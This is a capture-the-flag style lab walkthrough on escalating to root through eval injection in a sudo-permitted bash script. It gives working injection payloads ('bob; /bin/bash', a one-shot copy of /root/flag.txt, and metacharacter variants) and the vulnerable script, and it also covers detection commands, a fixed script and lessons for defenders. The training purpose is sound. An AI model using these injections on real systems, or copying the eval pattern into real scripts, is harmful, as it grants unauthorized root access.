# C03 · Station E — `eval` injection in a sudo'd script · ★★★☆

> **Chapter:** [[Chapter-03-Overview]] · **Previous:** [[C03-Station-D-Sudo-Wildcard-Symlink]]
> **Host:** `hollow-dmz-01` · **Foothold:** `labuser1 : password123` · **Goal:** read `/root/flag.txt`
> **Primitive:** pass shell-metacharacter argv into a sudo'd script that `eval`s it — `eval` re-parses the resulting string as shell code, which runs as root.

The sudoers rule allows any argv. The script is root-owned and locked. The bug is one line of bash: `eval "echo Added: $NAME"`. Every piece of trust in the chain is technically correct, except the piece that reads your input and feeds it to a shell parser.

---

## 1. Mission brief

An admin wrote a "contact adder" utility: takes a name, echoes it, appends it to a file. Added a sudoers rule so the ops team could add contacts without needing root. The script uses `eval` because an earlier version had fancy variable interpolation in the message. The eval is still there. Your argv is about to be shell code.

---

## 2. Recon

```bash
sudo -l
# (ALL) NOPASSWD: /opt/admin/add-contact.sh *
```

Read the rule:

| Token | Meaning |
|---|---|
| `(ALL) NOPASSWD:` | Run as any target user, no password. |
| `/opt/admin/add-contact.sh` | The exact script path. |
| **`*`** | **Any argv is accepted.** The wildcard at the end of the sudoers command spec means "the user may supply any arguments". |

The `*` on a sudoers command is different from the glob in Station D. Here it doesn't match a *filename* — it matches the *argv list*. Any arguments pass policy.

Read the script the rule points at:

```bash
cat /opt/admin/add-contact.sh
```

Expected:

```bash
#!/bin/bash
# add a contact to the list -- runs as root via sudo
# usage: /opt/admin/add-contact.sh <name>
NAME=$1
eval "echo Added: $NAME"
echo "$NAME" >> /opt/admin/contacts.txt 2>/dev/null
```

Four lines of logic, one fatal line.

| Line | What it does | The bug |
|---|---|---|
| `NAME=$1` | Assign the first positional argument to `NAME`. | Fine. |
| `eval "echo Added: $NAME"` | **Expand the string, then re-parse and execute it as a new shell command.** | The entire attack lives here. |
| `echo "$NAME" >> contacts.txt` | Append `NAME` to the contacts file, properly quoted. | Fine. |

`eval` is a shell built-in that takes a string, re-expands it, then runs the result as a shell command line. **Any shell metacharacter you supply becomes code.**

The script itself is locked down:

```bash
ls -la /opt/admin/add-contact.sh
# -rwxr-xr-x 1 root root ... /opt/admin/add-contact.sh    (0755 root — not writable by you)
```

So you can't edit the script (that would be Station B). You can only feed it argv.

---

## 3. The flaw (one sentence)

The sudoers rule forwards any argv to a script that interpolates `$1` into an `eval` — so a shell metacharacter in your argv becomes shell code, which `eval` runs as root.

---

## 4. The exploit

### Interactive — get a root shell

```bash
sudo /opt/admin/add-contact.sh 'bob; /bin/bash'
```

What lands:

```
Added: bob
root@hollow-dmz-01:/home/labuser1# id
uid=0(root) gid=0(root)
root@hollow-dmz-01:/home/labuser1# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

Walk the command:

| Token | What it does |
|---|---|
| `sudo /opt/admin/add-contact.sh` | Standard sudo invocation. Policy accepts the command. |
| `'bob; /bin/bash'` | Single-quoted argument so the outer shell (the one you typed this into) treats the whole thing as **one** argv entry. The `;` inside the quotes is **not** parsed by your shell — it goes to the script as literal text. |

Inside the script, after `NAME=$1`, the variable `NAME` has the value `bob; /bin/bash`. When `eval` fires, the command string becomes:

```
echo Added: bob; /bin/bash
```

`eval` now re-parses this as two commands separated by `;`:

1. `echo Added: bob` — prints "Added: bob".
2. `/bin/bash` — spawns an interactive bash. Because the whole script is running as root (sudo already transitioned), the spawned bash runs as root.

### Non-interactive — one-shot flag read

If you can't allocate a TTY, do the read inline:

```bash
sudo /opt/admin/add-contact.sh 'x; cp /root/flag.txt /tmp/flag; chmod 644 /tmp/flag'
cat /tmp/flag
```

`eval` runs three commands cleanly: `echo Added: x` (harmless), `cp /root/flag.txt /tmp/flag` (root reads flag, writes to /tmp), `chmod 644 /tmp/flag` (makes /tmp/flag world-readable). Then as labuser1, cat it.

This is the pattern the lab's self-test uses.

### Variations on the injection

The character that breaks out doesn't have to be `;`. Any shell metacharacter works:

| Injection | What `eval` sees | What happens |
|---|---|---|
| `bob; /bin/bash` | `echo Added: bob; /bin/bash` | Two commands. Second is a shell. |
| `bob && /bin/bash` | `echo Added: bob && /bin/bash` | Conditional — shell runs only if `echo` succeeds (it always does). |
| `` bob`id` `` | `echo Added: bob`id`` | Command substitution. `id` runs, output inlined into the echo. |
| `bob$(id)` | `echo Added: bob$(id)` | Same with `$()` syntax. |
| `bob\|tee /root/pwn` | `echo Added: bob\|tee /root/pwn` | Pipe — `echo`'s output tee'd to a file root owns. (Still useful.) |
| `$(sh)` | `echo Added: $(sh)` | Opens a root shell inside the command substitution. |

`;` is the simplest and loudest. The others exist for when quoting defences are partial.

---

## 5. Why it works (the mechanic)

Three layers compound.

1. **Sudo forwards argv as-is.** The sudoers `*` at the end means "accept any arguments". Sudo makes no attempt to sanitise — that would require semantic knowledge of every tool. It transitions to root (`setuid(0); setgid(0);`) and `execve`s the script with your argv intact.
2. **The script does a textual expansion first, then a second parse via `eval`.** `NAME=$1; eval "echo Added: $NAME"` is a **two-pass** operation:
   - Pass 1 (the inner `"…"` expansion): the string literal becomes `echo Added: <contents of $NAME>`. Shell variable expansion inlines your text — no quoting, no escaping.
   - Pass 2 (`eval`): bash re-parses the resulting string as a new shell command line. **At this point, every shell metacharacter in your argv is parsed as shell syntax.**
3. **`eval` runs as root.** Sudo already made this process root. Whatever `eval` executes inherits that.

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0` | `labuser1` | Shell parses `sudo /opt/admin/add-contact.sh 'bob; /bin/bash'`. The single quotes keep `bob; /bin/bash` as one argv entry. |
| `T+1` | sudo | Policy says yes (`*` accepts any argv). `setuid(0); execve("/opt/admin/add-contact.sh", ["add-contact.sh", "bob; /bin/bash"])`. |
| `T+1` | `/opt/admin/add-contact.sh` (root) | `NAME=$1` → `NAME` is `bob; /bin/bash`. |
| `T+1` | ditto | `eval "echo Added: $NAME"`. Expansion step builds the string `echo Added: bob; /bin/bash`. |
| `T+1` | `eval` | Re-parses as two commands: `echo Added: bob` and `/bin/bash`. |
| `T+1` | subshell (root) | Runs each in turn. `/bin/bash` becomes an interactive root prompt. |

This is the same root cause as [[C01-Station-D-Command-Injection]] (unsanitised argv flows into a shell call inside a privileged binary). Different language, different trigger, same bug.

---

## 6. Pitfalls

### 6a. Quoting the outer argument wrong

Your interactive shell parses the command line **first**, before sudo sees anything. If you write

```bash
sudo /opt/admin/add-contact.sh bob; /bin/bash
```

(no outer quotes), **your** shell parses `;` as a command separator — the `/bin/bash` spawned at that point is **your own labuser1 bash**, not root's. Sudo only sees `bob` as argv. Inside the script, eval runs `echo Added: bob` and that's it.

Always single-quote the full injection: `'bob; /bin/bash'`.

### 6b. The dangling `echo` text can bite

If the injected command needs to end cleanly, watch what trails `$NAME` in the eval string. On this box, nothing — the `eval` string is just `"echo Added: $NAME"`. But if the vulnerable eval were `eval "echo Added: $NAME to contacts.txt"`, then your injection becomes:

```
echo Added: bob; /bin/bash to contacts.txt
```

`eval` runs `echo Added: bob` (ok), then tries to run `/bin/bash` with args `to` and `contacts.txt` — which bash interprets as "run the script `to`" and fails. Fix: terminate the injection with `#`:

```bash
sudo /opt/admin/add-contact.sh 'bob; /bin/bash #'
# eval sees:  echo Added: bob; /bin/bash # to contacts.txt
# the # starts a shell comment -> rest of line ignored.
```

### 6c. Interactive shell behaviour in non-TTY contexts

`/bin/bash` without a TTY exits immediately. That's why the self-test uses the one-shot payload (`cp /root/flag.txt …`) instead of spawning a shell: the non-interactive invocation doesn't hang waiting for stdin.

### 6d. `eval` is not the only culprit

The same bug class appears in:

| Pattern | Why it's bad |
|---|---|
| `eval "$1"` | Classic. Obvious once you see it. |
| `sh -c "$CMD"` where `CMD` is interpolated | `sh -c` is a shell parser — same two-pass behaviour. |
| `` `command $USER_INPUT` `` | Backtick command substitution re-expands. |
| `$(command $USER_INPUT)` | `$()` command substitution — same. |
| `bash -c "echo $@"` | Any `-c` with interpolated user input. |
| `command $INPUT` (no quotes) with `INPUT` containing `;` | Not strictly eval, but word-splitting lets injection happen if you can get shell metacharacters through word splitting. |

Grep for `eval`, `sh -c`, backticks, `$()`, and any `bash -c`/`zsh -c` with interpolation inside every sudo'd script.

### 6e. "The quotes should protect me"

Common misread: "the `eval` is `"echo Added: $NAME"` — the quotes stop injection". They do **not**. Double-quoted strings in bash still expand `$VAR` *before* `eval` sees them. The quotes only stop word-splitting of the already-expanded string — too late. Nothing short of treating `$NAME` as a literal (e.g. `printf '%s\n' "$NAME"`, with no eval) is safe.

---

## 7. Blue team: detect

Pull every absolute path out of every sudoers rule and grep for dangerous shell patterns:

```bash
awk '/^[a-zA-Z]/ && /NOPASSWD/ {for (i=1; i<=NF; i++) if ($i ~ /^\//) print $i}' \
    /etc/sudoers /etc/sudoers.d/* 2>/dev/null \
  | sort -u \
  | xargs -r grep -HnE '\beval\b|\bsh[[:space:]]+-c\b|\bbash[[:space:]]+-c\b|`.*\$|\$\(.*\$' 2>/dev/null
```

Flag by flag:

| Token | What it does |
|---|---|
| `awk '… print $i'` | Pull every `/`-prefixed token from sudoers lines (the command paths). |
| `sort -u` | Dedupe. |
| `xargs -r grep -HnE 'pattern'` | For each command, print filename+line of any match. `-r` = don't run grep if the input was empty. `-H -n -E` = filename-prefixed, line-numbered, extended regex. |
| `\beval\b` | Word-boundary match on `eval`. |
| `\bsh[[:space:]]+-c\b`, `\bbash[[:space:]]+-c\b` | `-c` invocations. |
| `` `.*\$ `` | Backticks containing a `$` (user-var interpolation). |
| `\$\(.*\$` | `$(…)` containing a `$`. |

Any hit needs a human review — are the metacharacters coming from trusted input, or can the sudo'r reach them?

Secondary: static-analysis tools (`shellcheck`, `semgrep`) flag many of these too; wire them into CI for any script under `/opt/admin` or `/usr/local/sbin`.

---

## 8. Blue team: fix

Immediate:

```bash
# Rewrite the script to use safe printf instead of eval.
sudo tee /opt/admin/add-contact.sh <<'EOF' >/dev/null
#!/bin/bash
# add a contact to the list -- runs as root via sudo
# usage: /opt/admin/add-contact.sh <name>
set -euo pipefail
NAME=${1:?usage: add-contact.sh <name>}
# validate: only letters, digits, space, dot, dash, underscore
[[ $NAME =~ ^[A-Za-z0-9._\ -]+$ ]] || { echo "invalid name" >&2; exit 2; }
printf 'Added: %s\n' "$NAME"
printf '%s\n' "$NAME" >> /opt/admin/contacts.txt
EOF
sudo chmod 0755 /opt/admin/add-contact.sh
```

What changed:

- **No `eval`.** Period. `printf '%s\n' "$NAME"` prints the value verbatim — no re-parse, no shell interpretation.
- **Input validation.** `[[ … =~ regex ]]` with a tight allowlist stops anything weird from getting into the file at all, even though `printf` is already safe.
- **`set -euo pipefail`.** Fail fast on unset vars or non-zero exits.

Structural:

- **Never** use `eval`, `sh -c`, `bash -c`, backticks, or `$()` on user-supplied input inside a privileged script. Not with "careful quoting", not with escaping. Just don't.
- Prefer argv-passing to shell-stringing:
  ```bash
  /usr/bin/logger -- "added: $1"    # safe: argv, not shell
  mycommand -- "$1" "$2"            # safe: --, argv
  ```
- Narrow the sudoers spec — drop the trailing `*` if you can. Require an exact argument, or scope the wildcard to a specific prefix (`/opt/admin/add-contact.sh add`) so only prefix-matching argvs pass policy.
- Ship these scripts via config management with a `shellcheck` gate in CI. Every new rule, every edit, every merge.

---

## 9. What you learned

- **argv is *not* a string. `eval` makes it one.** Shell variables hold values; `eval` takes the current value, rebuilds a command line, and re-parses it as shell syntax. Any metacharacter in the value becomes code.
- **Two-pass parse is the whole bug.** The dangerous shape is "interpolate user data into a string, then pass that string to a shell parser (eval, sh -c, backticks, $())". Single-pass parse (argv, exec, printf '%s') is safe.
- **Same root cause as [[C01-Station-D-Command-Injection]].** That station was command injection in a SUID C program (via `system(argv[1])`). This one is command injection in a sudo'd bash script (via `eval "$NAME"`). Different tooling, same mistake.
- **Quoting in bash is a minefield.** Double quotes stop word-splitting but not variable expansion. Single quotes stop expansion but can't contain their own type. The only reliable mental model: **if your variable's value ever reaches a parser, it can be code — always.**
- **Validate inputs with allowlists, not blocklists.** A positive regex (`^[A-Za-z0-9._ -]+$`) is a proof-by-construction. A blocklist (`[[ $NAME != *';'* ]]`) is a race between the author's imagination and the attacker's.
- **`shellcheck` is free.** It flags `eval`, unquoted expansions, missing `set -u`, and a dozen other foot-guns. Every script under `/opt/admin` or `/usr/local/sbin` should pass it clean.

---

> Back to: [[Chapter-03-Overview]] · Chapter ends here.
> Related: [[C01-Station-D-Command-Injection]] · [[Blue-Team-Playbook]] · [[Glossary]]

Captured all five flags? You've owned sudo. Compare the through-line against [[Chapter-01-Overview]] and [[Chapter-02-Overview]]: *root trusts the thing the user controls*. Scripts, configs, directories, PATHs, filenames, argv, env vars — the surface is enormous; the mental model is small.
